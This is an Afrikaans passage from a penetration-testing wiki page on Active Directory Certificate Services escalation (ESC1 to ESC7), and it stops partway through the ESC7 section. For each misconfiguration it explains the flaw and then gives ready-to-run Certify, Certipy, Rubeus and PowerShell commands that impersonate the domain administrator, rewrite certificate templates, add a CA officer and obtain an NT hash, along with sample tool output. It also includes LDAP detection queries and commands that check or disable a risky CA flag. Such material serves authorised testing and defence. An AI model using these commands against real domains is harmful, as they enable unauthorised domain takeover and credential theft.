# <span class="translation-source-anchor" id="ad-cs-domain-escalation"></span>AD CS-domein-eskalasie

{{#include ../../../banners/hacktricks-training.md}}


**Dit is ’n opsomming van die eskalasietegniek-afdelings van die plasings:**

- [https://specterops.io/wp-content/uploads/sites/3/2022/06/Certified_Pre-Owned.pdf](https://specterops.io/wp-content/uploads/sites/3/2022/06/Certified_Pre-Owned.pdf)<sup>[[6]](#references)</sup>
- [https://research.ifcr.dk/certipy-4-0-esc9-esc10-bloodhound-gui-new-authentication-and-request-methods-and-more-7237d88061f7](https://research.ifcr.dk/certipy-4-0-esc9-esc10-bloodhound-gui-new-authentication-and-request-methods-and-more-7237d88061f7)<sup>[[7]](#references)</sup>
- [https://github.com/ly4k/Certipy](https://github.com/ly4k/Certipy)

## <span class="translation-source-anchor" id="misconfigured-certificate-templates---esc1"></span>Verkeerd gekonfigureerde sertifikaatsjablone – ESC1

### <span class="translation-source-anchor" id="explanation"></span>Verduideliking

### <span class="translation-source-anchor" id="misconfigured-certificate-templates---esc1-explained"></span>Verkeerd gekonfigureerde sertifikaatsjablone – ESC1 verduidelik

- **Die Enterprise-CA verleen inskrywingsregte aan gebruikers met lae voorregte.**
- **Bestuurdergoedkeuring is nie nodig nie.**
- **Geen handtekeninge van gemagtigde personeel word benodig nie.**
- **Sekuriteitsbeskrywers op sertifikaatsjablone is te permissief, wat gebruikers met lae voorregte toelaat om inskrywingsregte te verkry.**
- **Sertifikaatsjablone is so gekonfigureer dat hulle EKU’s definieer wat verifikasie moontlik maak:**
  - Uitgebreide sleutelgebruik-identifiseerders (EKU’s), soos kliëntverifikasie (OID 1.3.6.1.5.5.7.3.2), PKINIT-kliëntverifikasie (1.3.6.1.5.2.3.4), slimkaartaanmelding (OID 1.3.6.1.4.1.311.20.2.2), enige doel (OID 2.5.29.37.0) of geen EKU (SubCA), word ingesluit.
- **Die sjabloon laat versoekers toe om ’n subjectAltName in die sertifikaatondertekeningsversoek (CSR) in te sluit:**
  - Active Directory (AD) prioritiseer die subjectAltName (SAN) in ’n sertifikaat vir identiteitsverifikasie, indien dit teenwoordig is. Dit beteken dat ’n sertifikaat versoek kan word om enige gebruiker (byvoorbeeld ’n domeinadministrateur) na te boots deur die SAN in ’n CSR te spesifiseer. Of die versoeker ’n SAN kan spesifiseer, word aangedui deur die eienskap `mspki-certificate-name-flag` van die sertifikaatsjabloon se AD-objek. Hierdie eienskap is ’n bisvlag, en die teenwoordigheid van die vlag `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT` laat die versoeker toe om die SAN te spesifiseer.

> [!CAUTION]
> Hierdie instellings identifiseer ’n ESC1-sjabloonkandidaat, nie ’n voltooide nabootsingsroete nie. Kontroleer dat die teikenprinsipaal op ’n CA kan inskryf wat die sjabloon publiseer, dat CA-inskrywing toegelaat word en dat die uitgereikte sertifikaat aan die sterk SID-karteringsreëls van die verifikasiepunteindpunt voldoen. Huidige, gelapte KDC’s kan ’n aangevraagde UPN verwerp wanneer die sertifikaat se SID nie met die teiken ooreenstem nie; sien [Microsoft se riglyne vir sertifikaatkartering](https://support.microsoft.com/en-us/servicing/os/windows-server/2022/05/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers).

Inskrywingsregte wat aan **Domeinrekenaars** verleen word, kan ’n opgevoerde rekenaaridentiteit geskik maak, selfs wanneer die oorspronklike gebruiker nie kan inskryf nie. Beoordeel die rekenaarprinsipaal se regte afsonderlik. Kontroleer `msPKI-Minimal-Key-Size` voordat ’n versoek ingedien word: ’n sjabloon wat 4096-bis RSA-sleutels vereis, sal ’n kliënt se verstek van 2048 bis verwerp. ’n Teiken-SID wat in die versoek verskaf word, kan ’n SID-wanpassing net aanspreek wanneer die CA en KDC die resulterende sertifikaat en kartering aanvaar; nóg die sjabloonvlae nóg ’n Enroll-ACE alleen bewys dit.

Hierdie kenmerk word soms geaktiveer om produkte of ontplooiingsdienste te ondersteun wat HTTPS- of gasheersertifikate op die oomblik self genereer, of weens ’n gebrek aan begrip.

Daar word opgemerk dat die skep van ’n sertifikaat met hierdie opsie ’n waarskuwing veroorsaak, wat nie die geval is wanneer ’n bestaande sertifikaatsjabloon (soos die `WebServer`-sjabloon, waarby `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT` geaktiveer is) gedupliseer en dan aangepas word om ’n verifikasie-OID in te sluit.<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="abuse"></span>Misbruik

Om **kwesbare sertifikaatsjablone te vind** , kan jy die volgende uitvoer:

```bash
Certify.exe find /vulnerable
certipy find -username john@corp.local -password Passw0rd -dc-ip 172.16.126.128
```

Om **hierdie kwesbaarheid te misbruik om ’n administrateur na te boots** , kan jy die volgende uitvoer:

```bash
# Impersonate by setting SAN to a target principal (UPN or sAMAccountName)
Certify.exe request /ca:dc.domain.local-DC-CA /template:VulnTemplate /altname:administrator@corp.local

# Optionally pin the target's SID into the request (post-2022 SID mapping aware)
Certify.exe request /ca:dc.domain.local-DC-CA /template:VulnTemplate /altname:administrator /sid:S-1-5-21-1111111111-2222222222-3333333333-500

# Some CAs accept an otherName/URL SAN attribute carrying the SID value as well
Certify.exe request /ca:dc.domain.local-DC-CA /template:VulnTemplate /altname:administrator \
  /url:tag:microsoft.com,2022-09-14:sid:S-1-5-21-1111111111-2222222222-3333333333-500

# Certipy equivalent
certipy req -username john@corp.local -password Passw0rd! -target-ip ca.corp.local -ca 'corp-CA' \
  -template 'ESC1' -upn 'administrator@corp.local'
```

Daarna kan jy die gegenereerde **sertifikaat na `.pfx`** -formaat omskakel en dit weer gebruik om **met Rubeus of certipy te verifieer** :<sup>[[5]](#references)</sup>

```bash
Rubeus.exe asktgt /user:localdomain /certificate:localadmin.pfx /password:password123! /ptt
certipy auth -pfx 'administrator.pfx' -username 'administrator' -domain 'corp.local' -dc-ip 172.16.19.100
```

Die Windows-programme "Certreq.exe" en "Certutil.exe" kan gebruik word om die PFX te genereer: https://gist.github.com/b4cktr4ck2/95a9b908e57460d9958e8238f85ef8ee

Die sertifikaatsjablone in die konfigurasieskema van die AD-woud, spesifiek dié waarvoor geen goedkeuring of handtekeninge nodig is nie, wat ’n EKU vir kliëntverifikasie of slimkaartaanmelding het, en waarvoor die vlag `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT` geaktiveer is, kan opgespoor word deur die volgende LDAP-navraag uit te voer:

```
(&(objectclass=pkicertificatetemplate)(!(mspki-enrollmentflag:1.2.840.113556.1.4.804:=2))(|(mspki-ra-signature=0)(!(mspki-rasignature=*)))(|(pkiextendedkeyusage=1.3.6.1.4.1.311.20.2.2)(pkiextendedkeyusage=1.3.6.1.5.5.7.3.2)(pkiextendedkeyusage=1.3.6.1.5.2.3.4)(pkiextendedkeyusage=2.5.29.37.0)(!(pkiextendedkeyusage=*)))(mspkicertificate-name-flag:1.2.840.113556.1.4.804:=1))
```

## <span class="translation-source-anchor" id="misconfigured-certificate-templates---esc2"></span>Verkeerd gekonfigureerde sertifikaatsjablone – ESC2

### <span class="translation-source-anchor" id="explanation-1"></span>Verduideliking

Die tweede misbruikscenario is ’n variasie van die eerste:

1. Die ondernemings-CA verleen inskrywingsregte aan gebruikers met lae voorregte.
2. Die vereiste vir bestuurdergoedkeuring is gedeaktiveer.
3. Die vereiste vir gemagtigde handtekeninge is weggelaat.
4. ’n Te toegeeflike sekuriteitsbeskrywer op die sertifikaatsjabloon verleen sertifikaatinskrywingsregte aan gebruikers met lae voorregte.
5. **Die sertifikaatsjabloon is so gedefinieer dat dit die EKU Any Purpose of geen EKU insluit nie.**

Die **EKU Any Purpose** stel ’n aanvaller in staat om ’n sertifikaat vir **enige doel** te bekom, insluitend kliëntverifikasie, bedienerverifikasie, koderingsondertekening, ensovoorts. Dieselfde **tegniek wat vir ESC3 gebruik word** , kan aangewend word om hierdie scenario te misbruik.

Sertifikate met **geen EKU’s nie**, wat as ondergeskikte CA-sertifikate optree, kan vir **enige doel** misbruik word en kan **ook gebruik word om nuwe sertifikate te onderteken**. ’n Aanvaller kan dus ’n ondergeskikte CA-sertifikaat gebruik om arbitrêre EKU’s of velde in die nuwe sertifikate te spesifiseer.

Nuwe sertifikate wat vir **domeinverifikasie** geskep word, sal egter nie werk as die ondergeskikte CA nie deur die **`NTAuthCertificates`** -objek vertrou word nie; dit is die verstekinstelling. ’n Aanvaller kan nietemin steeds **nuwe sertifikate met enige EKU** en arbitrêre sertifikaatwaardes skep. Dit kan moontlik vir ’n wye verskeidenheid doeleindes **misbruik** word (bv. koderingsondertekening, bedienerverifikasie, ensovoorts) en kan beduidende gevolge hê vir ander toepassings in die netwerk, soos SAML, AD FS of IPSec.<sup>[[6]](#references)</sup>

Om sjablone wat by hierdie scenario pas in die konfigurasieskema van die AD-woud op te spoor, kan die volgende LDAP-navraag uitgevoer word:

```
(&(objectclass=pkicertificatetemplate)(!(mspki-enrollmentflag:1.2.840.113556.1.4.804:=2))(|(mspki-ra-signature=0)(!(mspki-rasignature=*)))(|(pkiextendedkeyusage=2.5.29.37.0)(!(pkiextendedkeyusage=*))))
```

## <span class="translation-source-anchor" id="misconfigured-enrolment-agent-templates---esc3"></span>Verkeerd gekonfigureerde inskrywingsagentsjablone – ESC3

### <span class="translation-source-anchor" id="explanation-2"></span>Verduideliking

Hierdie scenario is soos die eerste en tweede een, maar **misbruik** ’n **ander EKU** (Certificate Request Agent) en **2 verskillende sjablone** (daarom het dit 2 stelle vereistes),

Die **Certificate Request Agent-EKU** (OID 1.3.6.1.4.1.311.20.2.1), wat in Microsoft-dokumentasie as **Enrollment Agent** bekend staan, laat ’n prinsipaal toe om ’n **sertifikaat** **te bekom** **namens ’n ander gebruiker**.

Die **“inskrywingsagent”** skryf vir so ’n **sjabloon** in en gebruik die gevolglike **sertifikaat om ’n CSR namens die ander gebruiker mede te onderteken**. Dit **stuur** dan die **mede-ondertekende CSR** na die CA en skryf in vir ’n **sjabloon** wat **“inskrywing namens” toelaat**, en die CA reageer met ’n **sertifikaat wat aan die “ander” gebruiker behoort**.<sup>[[6]](#references)</sup>

**Vereistes 1:**

- Die Enterprise CA verleen inskrywingsregte aan gebruikers met lae voorregte.
- Die vereiste vir bestuurdergoedkeuring word weggelaat.
- Geen vereiste vir gemagtigde handtekeninge nie.
- Die sekuriteitsbeskrywing van die sertifikaatsjabloon is buitensporig permissief en verleen inskrywingsregte aan gebruikers met lae voorregte.
- Die sertifikaatsjabloon bevat die Certificate Request Agent-EKU, wat die versoek van ander sertifikaatsjablone namens ander prinsipale moontlik maak.

**Vereistes 2:**

- Die Enterprise CA verleen inskrywingsregte aan gebruikers met lae voorregte.
- Bestuurdergoedkeuring word omseil.
- ’n Teikensjabloon van weergawe 1 kan ’n inskrywingsagent aanvaar sonder nuwer, fyner uitreikingsbeleidskontroles; vir weergawe 2 of nuwer moet die toepassingsbeleidsvereistes vir uitreiking en gemagtigde handtekeninge beoordeel word, eerder as om die sjabloon bloot op grond van sy weergawe uit te sluit.
- ’n EKU wat in die sertifikaatsjabloon gedefinieer is, laat domeinstawing toe.
- Beperkings op inskrywingsagente word nie op die CA toegepas nie.

Die teikensjabloon moet ook deur die gekose CA gepubliseer word, die teikenrekening toelaat om in te skryf en die beoogde gebruik vir domeinstawing ondersteun. Kontroleer die vereiste onderwerp-/SAN-kenmerke op daardie rekening; byvoorbeeld, ’n sjabloon wat ’n onderwerp-e-posadres uit AD saamstel, kan nie vir ’n rekening uitreik wat nie die vereiste `mail`-waarde het nie. ’n Agentsertifikaat alleen voldoen nie aan hierdie vereistes vir die teikensjabloon nie.

### <span class="translation-source-anchor" id="abuse-1"></span>Misbruik

Jy kan [**Certify**](https://github.com/GhostPack/Certify) of [**Certipy**](https://github.com/ly4k/Certipy) gebruik om hierdie scenario te misbruik:<sup>[[4]](#references)</sup>

```bash
# Request an enrollment agent certificate
Certify.exe request /ca:DC01.DOMAIN.LOCAL\DOMAIN-CA /template:Vuln-EnrollmentAgent
certipy req -username john@corp.local -password Passw0rd! -target-ip ca.corp.local' -ca 'corp-CA' -template 'templateName'

# Enrollment agent certificate to issue a certificate request on behalf of
# another user to a template that allow for domain authentication
Certify.exe request /ca:DC01.DOMAIN.LOCAL\DOMAIN-CA /template:User /onbehalfof:CORP\itadmin /enrollment:enrollmentcert.pfx /enrollcertpwd:asdf
certipy req -username john@corp.local -password Pass0rd! -target-ip ca.corp.local -ca 'corp-CA' -template 'User' -on-behalf-of 'corp\administrator' -pfx 'john.pfx'

# Use Rubeus with the certificate to authenticate as the other user
Rubeu.exe asktgt /user:CORP\itadmin /certificate:itadminenrollment.pfx /password:asdf
```

Enterprise-CA’s kan beperk watter **gebruikers** ’n **inskrywingsagentsertifikaat** mag **verkry** , in watter sjablone inskrywings**agente** mag inskryf, en namens watter **rekeninge** die inskrywingsagent mag optree. Dit word bereik deur die `certsrc.msc` **inprop** oop te maak, **regs te klik op die CA**, **Eienskappe te klik** en dan na die “Enrollment Agents”-oortjie te **navigeer** .

Daar word egter opgemerk dat die **verstek** -instelling vir CA's “**Do not restrict enrollment agents**” is. Wanneer administrateurs die beperking op enrollment agents aktiveer deur dit op “Restrict enrollment agents” te stel, bly die verstekopstelling uiters permissief. Dit laat **Everyone** toe om toegang te hê om as enigiemand in alle sjablone in te skryf.

### <span class="translation-source-anchor" id="windows-only-powershell-pocs-with-certi-bhai"></span>Slegs-Windows PowerShell-PoC's met Certi-Bhai

[**Certi-Bhai**](https://github.com/incredibleindishell/Certi-Bhai) oefen ESC1 en ESC2/ESC3 uit sonder Certify of Certipy. Die skrifte daarvan skep 'n uitvoerbare 2048-bis RSA-sleutel met die `X509Enrollment` COM-API, bou 'n PKCS#10-versoek, ontdek die eerste `pKIEnrollmentService` deur LDAP, dien dit in deur `CertificateAuthority.Request`, installeer die antwoord in `Cert:\CurrentUser\My` en voer 'n Base64-geënkodeerde PFX uit. Die ESC1-skrif voeg 'n aanvallergekose UPN SAN by (`XCN_CERT_ALT_NAME_USER_PRINCIPLE_NAME`, waarde `0xb`), terwyl die ESC2/ESC3-skrifte die eerste sertifikaat gebruik om 'n PKCS#7-versoek namens iemand te onderteken.<sup>[[27]](#references)</sup>

```powershell
# ESC1: supply the identity in the subject and UPN SAN
.\ESC1\esc1.ps1 -subjectName "CN=Administrator,CN=Users,DC=corp,DC=local" `
  -altName "administrator@corp.local" -templateName "VulnESC1" -pfxPass "PfxPass!"

# ESC2/ESC3: obtain an agent-capable certificate, then enroll for the target
.\ESC3\esc3_working.ps1 -templateName "VulnEnrollmentAgent" `
  -target_user "administrator" -domain "CORP" -pfxPass "PfxPass!"
```

Die skrifte druk die Base64 van die **PFX** af, wat die private sleutel insluit, vir direkte gebruik met Rubeus. Moenie dit vervang met `[Convert]::ToBase64String($cert.RawData)` nie: `RawData` enkodeer slegs die publieke sertifikaat en kan nie die PKINIT-versoek onderteken nie.<sup>[[5]](#references)[[27]](#references)</sup>

```powershell
Rubeus.exe asktgt /user:administrator /certificate:<BASE64_PFX> /password:PfxPass! /nowrap
```

## <span class="translation-source-anchor" id="vulnerable-certificate-template-access-control---esc4"></span>Toegangsbeheer vir kwesbare sertifikaatsjablone - ESC4

### <span class="translation-source-anchor" id="explanation-3"></span>**Verduideliking**

Die **sekuriteitsbeskrywer** op **sertifikaatsjablone** bepaal watter **toestemmings** spesifieke **AD-prinsipale** met betrekking tot die sjabloon het.

Indien ’n **aanvaller** die nodige **toestemmings** het om ’n **sjabloon** te **wysig** en enige **uitbuitbare wanopstellings** **in te stel** wat in **vorige afdelings** uiteengesit is, in te stel, kan voorregte-escalasie moontlik gemaak word.

Noemenswaardige toestemmings wat op sertifikaatsjablone van toepassing is, sluit in:<sup>[[6]](#references)</sup>

- **Owner:** Verleen implisiete beheer oor die objek, wat die wysiging van enige eienskappe moontlik maak.
- **FullControl:** Verleen volle gesag oor die objek, insluitend die vermoë om enige eienskappe te wysig.
- **WriteOwner:** Laat toe dat die objek se eienaar verander word na 'n prinsipaal onder die aanvaller se beheer.
- **WriteDacl:** Laat die wysiging van toegangsbeheer toe, wat moontlik aan 'n aanvaller FullControl kan verleen.
- **WriteProperty:** Magtig die redigering van enige objek-eienskappe.

Gaan ook die DACL op die `CN=Certificate Templates,CN=Public Key Services,CN=Services,...`-houer na. 'n Toepaslike `CreateChild`-ACE wat tot die [`pKICertificateTemplate`-klas](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adsc/db4b45f7-e57a-4ae1-9b8f-1b107b69d98c) beperk is, of breë volle beheer, kan gebruik word om 'n nuwe sjabloonobjek te skep. [Microsoft dokumenteer](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-wcce/9279abb2-3dfa-4631-845c-43c187ac4b44) dat hierdie sjabloonobjekte in die houer gehou word. Gaan ooreenstemmende weier-ACE's en oorerwing na voordat jy besluit of die skepping sal slaag. ’n Geskepte sjabloon reik nie vanself ’n sertifikaat uit nie: ’n sertifikaatowerheid (CA) moet dit publiseer, die aanvraende prinsipaal moet inskrywingstoegang hê, en die sertifikaat moet by die beoogde identiteit by die stawingseindpunt pas.

### <span class="translation-source-anchor" id="abuse-2"></span>Misbruik

Om prinsipale met wysigingsregte op sjablone en ander PKI-objekte te identifiseer, lys hulle met Certify:

```bash
Certify.exe find /showAllPermissions
Certify.exe pkiobjects /domain:corp.local /showAdmins
```

’n Voorbeeld van ’n voorregeskalering soos die vorige een:

<figure><img src="../../../images/image (814).png" alt=""><figcaption></figcaption></figure>

ESC4 is wanneer ’n gebruiker skryfregte op ’n sertifikaatsjabloon het. Dit kan byvoorbeeld misbruik word om die konfigurasie van die sertifikaatsjabloon te vervang en die sjabloon sodoende kwesbaar vir ESC1 te maak.

’n Sjabloon wat die inskrywer reeds toelaat om die onderwerp te verskaf, maar net bedienerstawing as gebruik het, is nie op sigself ’n sjabloon vir gebruikersaanmelding nie. Met doeltreffende regte om sjablone te beheer, kan ’n aanvaller die stawing-EKU’s of toepassingsbeleide daarvan verander voordat ’n sertifikaat aangevra word; [Microsoft dokumenteer die aanmeldingsdoel van die Smartcard Logon-EKU](https://learn.microsoft.com/en-us/windows-server/identity/ad-cs/certificate-template-concepts). Verifieer dat ’n CA die gewysigde sjabloon publiseer, dat die aanvraer kan inskryf, dat die goedkeurings-/handtekeningvereistes nagekom word, en dat die uitgereikte sertifikaat by die beoogde rekening pas. Veral [domeinbeheerders met die Full Enforcement-regstelling](https://support.microsoft.com/en-us/servicing/os/windows-server/2022/05/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers) verwerp sertifikate sonder sterk kartering; om ’n teiken-UPN by ’n versoek te voeg, omseil nie daardie vereiste nie.

Soos ons in die pad hierbo kan sien, het net `JOHNPC` hierdie voorregte, maar ons gebruiker `JOHN` het die nuwe `AddKeyCredentialLink`-verbinding na `JOHNPC`. Aangesien hierdie tegniek met sertifikate verband hou, het ek hierdie aanval ook geïmplementeer, wat as [Shadow Credentials](https://posts.specterops.io/shadow-credentials-abusing-key-trust-account-mapping-for-takeover-8ee1a53566ab) bekend staan.<sup>[[8]](#references)</sup> Hier is ’n kort voorsmakie van Certipy se `shadow auto`-opdrag om die slagoffer se NT-hash te bekom.

```bash
certipy shadow auto 'corp.local/john:Passw0rd!@dc.corp.local' -account 'johnpc'
```

**Certipy** kan die konfigurasie van ’n sertifikaatsjabloon met ’n enkele opdrag vervang. **By verstek** sal Certipy die konfigurasie **vervang** om dit **kwesbaar vir ESC1** te maak. Ons kan ook die **`-save-old`-parameter spesifiseer om die ou konfigurasie te stoor**, wat nuttig sal wees om die konfigurasie ná ons aanval te **herstel** .

```bash
# Make template vuln to ESC1
certipy template -username john@corp.local -password Passw0rd -template ESC4-Test -save-old

# Exploit ESC1
certipy req -username john@corp.local -password Passw0rd -ca corp-DC-CA -target ca.corp.local -template ESC4-Test -upn administrator@corp.local

# Restore config
certipy template -username john@corp.local -password Passw0rd -template ESC4-Test -configuration ESC4-Test.json
```

## <span class="translation-source-anchor" id="vulnerable-pki-object-access-control---esc5"></span>Toegangsbeheer vir kwesbare PKI-objekte – ESC5

### <span class="translation-source-anchor" id="explanation-4"></span>Verduideliking

Die uitgebreide web van onderling gekoppelde ACL-gebaseerde verhoudings, wat verskeie objekte buiten sertifikaatsjablone en die sertifikaatowerheid insluit, kan die sekuriteit van die hele AD CS-stelsel beïnvloed. Hierdie objekte, wat sekuriteit beduidend kan beïnvloed, sluit die volgende in:

- Die AD-rekenaarobjek van die CA-bediener, wat deur meganismes soos S4U2Self of S4U2Proxy gekompromitteer kan word.
- Die RPC/DCOM-bediener van die CA-bediener.
- Enige afstammeling-AD-objek of houer binne die spesifieke houerpad `CN=Public Key Services,CN=Services,CN=Configuration,DC=<DOMAIN>,DC=<COM>`. Hierdie pad sluit onder meer houers en objekte in soos die Certificate Templates-houer, Certification Authorities-houer, die NTAuthCertificates-objek en die Enrollment Services-houer.

Die sekuriteit van die PKI-stelsel kan in die gedrang kom as ’n aanvaller met lae voorregte beheer oor enige van hierdie kritieke komponente verkry.<sup>[[6]](#references)</sup>

## EDITF_ATTRIBUTESUBJECTALTNAME2 - ESC6

### <span class="translation-source-anchor" id="explanation-5"></span>Verduideliking

Die onderwerp wat in die [**CQure Academy-plasing**](https://cqureacademy.com/blog/enhanced-key-usage) bespreek word, raak ook aan die implikasies van die **`EDITF_ATTRIBUTESUBJECTALTNAME2`** -vlag, soos deur Microsoft uiteengesit. Wanneer hierdie konfigurasie op ’n Sertifiseringsowerheid (CA) geaktiveer is, laat dit toe dat **gebruiker-gedefinieerde waardes** in die **alternatiewe onderwerpnaam** vir **enige versoek** ingesluit word, insluitend versoeke wat uit Active Directory® saamgestel is. Gevolglik stel hierdie moontlikheid ’n **indringer** in staat om via **enige sjabloon** in te skryf wat vir domein-**stawing** opgestel is—spesifiek dié wat inskrywing deur **gebruikers sonder voorregte** toelaat, soos die standaardgebruikersjabloon. Gevolglik kan ’n sertifikaat verkry word waarmee die indringer as ’n domeinadministrateur of **enige ander aktiewe entiteit** binne die domein kan staaf.<sup>[[9]](#references)</sup>

**Let wel**: Die metode om **alternatiewe name** by ’n Sertifikaatondertekeningsversoek (CSR) te voeg deur die `-attrib "SAN:"`-argument in `certreq.exe` (wat as “Naam-waarde-pare” bekend staan), **verskil** van die ontginningsmetode vir SAN’s in ESC1. Die verskil lê hier in **hoe rekeninginligting ingesluit word**—in ’n sertifikaatkenmerk eerder as ’n uitbreiding.

### <span class="translation-source-anchor" id="abuse-3"></span>Misbruik

Om te verifieer of die instelling geaktiveer is, kan organisasies die volgende opdrag met `certutil.exe` gebruik:

```bash
certutil -config "CA_HOST\CA_NAME" -getreg "policy\EditFlags"
```

Hierdie bewerking maak in wese gebruik van **afstandtoegang tot die register**; daarom kan ’n alternatiewe metode wees:

```bash
reg.exe query \\<CA_SERVER>\HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Services\CertSvc\Configuration\<CA_NAME>\PolicyModules\CertificateAuthority_MicrosoftDefault.Policy\ /v EditFlags
```

Gereedskap soos [**Certify**](https://github.com/GhostPack/Certify) en [**Certipy**](https://github.com/ly4k/Certipy) kan hierdie verkeerde konfigurasie opspoor en dit uitbuit:<sup>[[4]](#references)</sup>

```bash
# Detect vulnerabilities, including this one
Certify.exe find

# Exploit vulnerability
Certify.exe request /ca:dc.domain.local\theshire-DC-CA /template:User /altname:localadmin
certipy req -username john@corp.local -password Passw0rd -ca corp-DC-CA -target ca.corp.local -template User -upn administrator@corp.local
```

Om hierdie instellings te verander, kan die volgende opdrag vanaf enige werkstasie uitgevoer word, mits ’n mens **domeinadministrateur-** regte of ekwivalent het:

```bash
certutil -config "CA_HOST\CA_NAME" -setreg policy\EditFlags +EDITF_ATTRIBUTESUBJECTALTNAME2
```

Om hierdie konfigurasie in jou omgewing te deaktiveer, kan die vlag verwyder word met:

```bash
certutil -config "CA_HOST\CA_NAME" -setreg policy\EditFlags -EDITF_ATTRIBUTESUBJECTALTNAME2
```

> [!WARNING]
> Ná die sekuriteitsopdaterings van Mei 2022 sal nuut uitgereikte **sertifikate** ’n **sekuriteitsuitbreiding** bevat waarin die **`objectSid`-eienskap van die versoeker** opgeneem is. Vir ESC1 word hierdie SID uit die gespesifiseerde SAN afgelei. Vir **ESC6** weerspieël die SID egter die **`objectSid` van die versoeker**, nie die SAN nie.\
> Om ESC6 uit te buit, moet die stelsel kwesbaar wees vir ESC10 (Swak sertifikaatkarterings), wat **die SAN bo die nuwe sekuriteitsuitbreiding prioritiseer**.

## <span class="translation-source-anchor" id="vulnerable-certificate-authority-access-control---esc7"></span>Toegangsbeheer vir kwesbare sertifiseringsowerhede - ESC7

### <span class="translation-source-anchor" id="attack-1"></span>Aanval 1

#### <span class="translation-source-anchor" id="explanation-6"></span>Verduideliking

Toegangsbeheer vir ’n sertifiseringsowerheid word gehandhaaf deur ’n stel toestemmings wat die CA se handelinge beheer. Hierdie toestemmings kan besigtig word deur `certsrv.msc` te open, met die regtermuisknoppie op ’n CA te klik, eienskappe te kies en dan na die Sekuriteit-oortjie te gaan. Daarbenewens kan toestemmings met die PSPKI-module opgesom word deur opdragte soos:

```bash
Get-CertificationAuthority -ComputerName dc.domain.local | Get-CertificationAuthorityAcl | select -expand Access
```

Dit bied insig in die primêre regte, naamlik **`ManageCA`** en **`ManageCertificates`**, wat onderskeidelik ooreenstem met die rolle “CA-administrateur” en “Sertifikaatbestuurder”.<sup>[[6]](#references)</sup>

#### <span class="translation-source-anchor" id="abuse-4"></span>Misbruik

Die besit van **`ManageCA`** -regte op ’n sertifikaatowerheid stel die gebruiker in staat om instellings op afstand met PSPKI te manipuleer. Dit sluit in om die **`EDITF_ATTRIBUTESUBJECTALTNAME2`** -vlag te wissel om SAN-spesifikasie in enige sjabloon toe te laat, ’n kritieke aspek van domein-escalasie.

Hierdie proses kan vereenvoudig word deur PSPKI se **Enable-PolicyModuleFlag** -cmdlet te gebruik, sodat wysigings aangebring kan word sonder direkte interaksie met die grafiese gebruikerskoppelvlak.

Die besit van **`ManageCertificates`** -regte maak dit moontlik om hangende versoeke goed te keur, en omseil sodoende die beveiliging “goedkeuring deur die CA-sertifikaatbestuurder”.

’n Kombinasie van die **Certify** - en **PSPKI** -modules kan gebruik word om ’n sertifikaat aan te vra, goed te keur en af te laai:

```bash
# Request a certificate that will require an approval
Certify.exe request /ca:dc.domain.local\theshire-DC-CA /template:ApprovalNeeded
[...]
[*] CA Response      : The certificate is still pending.
[*] Request ID       : 336
[...]

# Use PSPKI module to approve the request
Import-Module PSPKI
Get-CertificationAuthority -ComputerName dc.domain.local | Get-PendingRequest -RequestID 336 | Approve-CertificateRequest

# Download the certificate
Certify.exe download /ca:dc.domain.local\theshire-DC-CA /id:336
```

### <span class="translation-source-anchor" id="attack-2"></span>Aanval 2

#### <span class="translation-source-anchor" id="explanation-7"></span>Verduideliking

> [!WARNING]
> In die **vorige aanval** is **`Manage CA`** -toestemmings gebruik om die **EDITF_ATTRIBUTESUBJECTALTNAME2** -vlag **te aktiveer** om die **ESC6-aanval** uit te voer, maar dit sal geen uitwerking hê voordat die CA-diens (`CertSvc`) herbegin word nie. Wanneer ’n gebruiker die `Manage CA`-toegangsreg het, word dié gebruiker ook toegelaat om **die diens te herbegin**. Dit **beteken egter nie dat die gebruiker die diens op afstand kan herbegin nie**. Verder werk E**SC6 dalk nie sommer uit die boks uit nie** in die meeste gelapte omgewings weens die sekuriteitsopdaterings van Mei 2022.

Daarom word ’n ander aanval hier aangebied.

Perquisites:

- Slegs **`ManageCA`-toestemming**
- **`Manage Certificates`** -toestemming (kan van **`ManageCA`** toegeken word)
- Die sertifikaatsjabloon **`SubCA`** moet **geaktiveer** wees (kan vanaf **`ManageCA`** geaktiveer word)

Die tegniek berus op die feit dat gebruikers met die `Manage CA`- _en_ `Manage Certificates`-toegangsreg **mislukte sertifikaatversoeke kan uitreik**. Die **`SubCA`** -sertifikaatsjabloon is **kwesbaar vir ESC1**, maar **slegs administrateurs** kan vir die sjabloon inskryf. Dus kan ’n **gebruiker** **versoek** om vir die **`SubCA`** in te skryf—wat **geweier** sal word—maar **dan later deur die bestuurder uitgereik word**.<sup>[[6]](#references)</sup>

#### <span class="translation-source-anchor" id="abuse-5"></span>Misbruik

Jy kan vir jouself die **`Manage Certificates`-toegangsreg toeken** deur jou gebruiker as ’n nuwe beampte by te voeg.

```bash
certipy ca -ca 'corp-DC-CA' -add-officer john -username john@corp.local -password Passw0rd
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Successfully added officer 'John' on 'corp-DC-CA'
```

Die **`SubCA`** -sjabloon kan **op die CA geaktiveer word** met die `-enable-template`-parameter. Die `SubCA`-sjabloon is by verstek geaktiveer.

```bash
# List templates
certipy ca -username john@corp.local -password Passw0rd! -target-ip ca.corp.local -ca 'corp-CA' -enable-template 'SubCA'
## If SubCA is not there, you need to enable it

# Enable SubCA
certipy ca -ca 'corp-DC-CA' -enable-template SubCA -username john@corp.local -password Passw0rd
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Successfully enabled 'SubCA' on 'corp-DC-CA'
```

As ons aan die voorvereistes vir hierdie aanval voldoen het, kan ons begin deur **'n sertifikaat aan te vra op grond van die `SubCA`-sjabloon**.

**Hierdie versoek sal geweier word**, maar ons sal die private sleutel stoor en die versoek-ID aanteken.

```bash
certipy req -username john@corp.local -password Passw0rd -ca corp-DC-CA -target ca.corp.local -template SubCA -upn administrator@corp.local
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Requesting certificate via RPC
[-] Got error while trying to request certificate: code: 0x80094012 - CERTSRV_E_TEMPLATE_DENIED - The permissions on the certificate template do not allow the current user to enroll for this type of certificate.
[*] Request ID is 785
Would you like to save the private key? (y/N) y
[*] Saved private key to 785.key
